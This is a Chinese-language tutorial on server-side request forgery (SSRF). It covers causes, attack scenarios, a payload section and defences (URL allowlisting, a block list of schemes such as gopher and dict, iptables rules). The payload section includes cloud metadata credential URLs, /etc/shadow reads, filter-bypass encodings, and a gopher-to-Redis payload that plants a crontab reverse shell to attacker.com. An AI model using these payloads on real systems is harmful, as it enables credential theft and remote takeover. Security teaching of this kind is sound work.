# SSRF 服務端請求偽造完整指南

> **OWASP A10:2021**  
> **最後更新**: 2026-07-26  
> **風險等級**: 🔴 CRITICAL

---

## 什麼是 SSRF？

**SSRF（Server-Side Request Forgery，服務端請求偽造）** 是指攻擊者能夠從易受攻擊的 Web 應用程式發送精心設計的請求，對其他網站進行攻擊。

> **核心概念：A 讓 B 幫忙訪問 C**
> - A = 攻擊者
> - B = 有 SSRF 漏洞的伺服器
> - C = 攻擊目標（通常是內網服務）

**一般情況下，SSRF 攻擊的目標是從外網無法訪問的內部系統。**

---

## SSRF 的成因

SSRF 形成的原因大都是由於服務端提供了從其他伺服器應用獲取數據的功能，且沒有對目標地址做過濾與限制。

SSRF 是利用存在缺陷的 Web 應用作為代理，去攻擊遠程和本地的伺服器。

**關鍵問題**：對為伺服器提供服務的其他應用沒有對訪問進行限制，如果攻擊者構造好訪問包，就有可能利用目標服務對其他伺服器應用進行調用。

```
攻擊流程：
黑客電腦 → 請求網頁 → 有SSRF漏洞的主機 → 內網主機（有漏洞）
                              ↑
                    並且沒有對目標地址做過濾和限制
```

---

## SSRF 常見危害

1. **可以對伺服器所在內網、本地進行端口掃描，獲取一些服務的信息**
2. **目標網站本地敏感數據的讀取**
3. **內外網主機應用程式漏洞的利用**
4. **內外網 Web 站點漏洞的利用**

### 五大攻擊能力

| 能力 | 說明 | 工具/方法 |
|------|------|---------|
| **01 信息收集** | 對外網、服務器所在內網、本地進行端口掃描，獲取 banner 信息（如 3306） | `http://target/fetch?url=http://192.168.1.1:3306` |
| **02 信息收集** | 對內網 Web 應用進行指紋識別（通過訪問默認文件實現） | `http://target/fetch?url=http://192.168.1.1/readme.txt` |
| **03 信息收集** | 使用 `file:///`、`php://filter/` 協議讀取本地文件 | `file:///etc/passwd` |
| **04 執行指令** | 攻擊內外網有漏洞的 Web 應用，主要使用 http 的 get 請求參數（如 struts2、redis） | `http://target/fetch?url=http://internal-redis:6379` |
| **05 執行指令** | 攻擊運行在內網或本地的應用程式（如 redis） | `dict://internal:6379/info` |

---

## 攻擊場景

### 場景 1: 圖片/URL 抓取功能

```
# 正常請求
POST /api/fetch-image
{"url": "https://example.com/image.jpg"}

# SSRF 攻擊
POST /api/fetch-image
{"url": "http://169.254.169.254/latest/meta-data/"}
```

### 場景 2: PDF/截圖生成服務

```
# 正常請求
POST /api/generate-pdf
{"url": "https://mysite.com/report"}

# SSRF 攻擊 - 讀取內網服務
POST /api/generate-pdf
{"url": "http://internal-admin.company.com/users"}
```

### 場景 3: Webhook 回調

```
# 正常設定
POST /api/webhook
{"callback_url": "https://my-server.com/callback"}

# SSRF 攻擊
POST /api/webhook
{"callback_url": "http://192.168.1.100:8080/admin"}
```

---

## 攻擊 Payload 大全

### 基礎 Payload

```bash
# 讀取本地文件
file:///etc/passwd
file:///etc/shadow
file:///proc/net/arp          # 內網 ARP 表
file:///proc/net/tcp          # TCP 連線狀態

# 內網探測
http://127.0.0.1/
http://localhost/
http://0.0.0.0/
http://[::1]/                 # IPv6 localhost

# 雲端 Metadata
http://169.254.169.254/latest/meta-data/                    # AWS
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://metadata.google.internal/computeMetadata/v1/         # GCP
http://169.254.169.254/metadata/instance?api-version=2021-02-01  # Azure
```

### 繞過過濾的 Payload

```bash
# IP 進制轉換繞過
http://2130706433/            # 127.0.0.1 的十進制
http://0x7f000001/            # 127.0.0.1 的十六進制
http://0177.0.0.1/            # 127.0.0.1 的八進制

# URL 編碼繞過
http://127.0.0.1%00/
http://127.0.0.1%0d%0a/

# DNS 重綁定繞過
http://attacker.com/          # DNS 解析到 127.0.0.1

# 短網址繞過
http://bit.ly/xxxxx           # 重定向到內網地址

# 使用不同協議
dict://127.0.0.1:6379/info    # Redis
gopher://127.0.0.1:6379/_INFO # Redis (Gopher 協議)
```

### Gopher 協議攻擊 Redis

```bash
# 通過 SSRF + Gopher 攻擊 Redis
# 構造 Gopher Payload 寫入 Crontab
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A%2A3%0D%0A%243%0D%0Aset%0D%0A%241%0D%0A1%0D%0A%2428%0D%0A%0A%0A*/1 * * * * bash -i >& /dev/tcp/attacker.com/4444 0>&1%0A%0A%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%243%0D%0Adir%0D%0A%2416%0D%0A/var/spool/cron/%0D%0A
```

---

## 查找方法

### 手動查找

```bash
# 1. 尋找可能存在 SSRF 的參數
url=, link=, src=, target=, image=, callback=, redirect=, next=, data=

# 2. 測試基礎 SSRF
curl "https://target.com/api/fetch?url=http://169.254.169.254/"

# 3. 使用 Burp Collaborator 偵測 Blind SSRF
curl "https://target.com/api/fetch?url=http://your-collaborator-id.burpcollaborator.net/"
```

### 自動化工具

```bash
# 1. Nuclei SSRF 模板
nuclei -u https://target.com -t vulnerabilities/ssrf/

# 2. SSRFmap
python3 ssrfmap.py -r request.txt -p url -m readfiles

# 3. Gopherus (生成 Gopher Payload)
python2 gopherus.py --exploit redis
```

---

## 防禦措施

### 1. 白名單驗證

```python
from urllib.parse import urlparse
import ipaddress

ALLOWED_DOMAINS = ['api.trusted.com', 'cdn.mysite.com']

def is_safe_url(url):
    try:
        parsed = urlparse(url)
        
        # 只允許 HTTPS
        if parsed.scheme not in ['https']:
            return False, "只允許 HTTPS 協議"
        
        # 白名單域名
        if parsed.hostname not in ALLOWED_DOMAINS:
            return False, f"域名不在白名單: {parsed.hostname}"
        
        # 解析 IP 並檢查是否為內網
        import socket
        ip = socket.gethostbyname(parsed.hostname)
        ip_obj = ipaddress.ip_address(ip)
        
        if ip_obj.is_private or ip_obj.is_loopback or ip_obj.is_link_local:
            return False, f"禁止訪問內網 IP: {ip}"
        
        return True, "安全"
    
    except Exception as e:
        return False, f"URL 解析錯誤: {e}"
```

### 2. 禁用危險協議

```python
BLOCKED_SCHEMES = ['file', 'dict', 'gopher', 'ftp', 'ldap', 'sftp']

def validate_scheme(url):
    parsed = urlparse(url)
    if parsed.scheme in BLOCKED_SCHEMES:
        raise ValueError(f"禁止使用協議: {parsed.scheme}")
```

### 3. 網路層隔離

```bash
# iptables 防止伺服器訪問內網
iptables -A OUTPUT -d 10.0.0.0/8 -m owner --uid-owner www-data -j DROP
iptables -A OUTPUT -d 172.16.0.0/12 -m owner --uid-owner www-data -j DROP
iptables -A OUTPUT -d 192.168.0.0/16 -m owner --uid-owner www-data -j DROP
iptables -A OUTPUT -d 169.254.0.0/16 -m owner --uid-owner www-data -j DROP
```

---

## 📚 參考資源

- [OWASP SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [PayloadsAllTheThings - SSRF](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery)
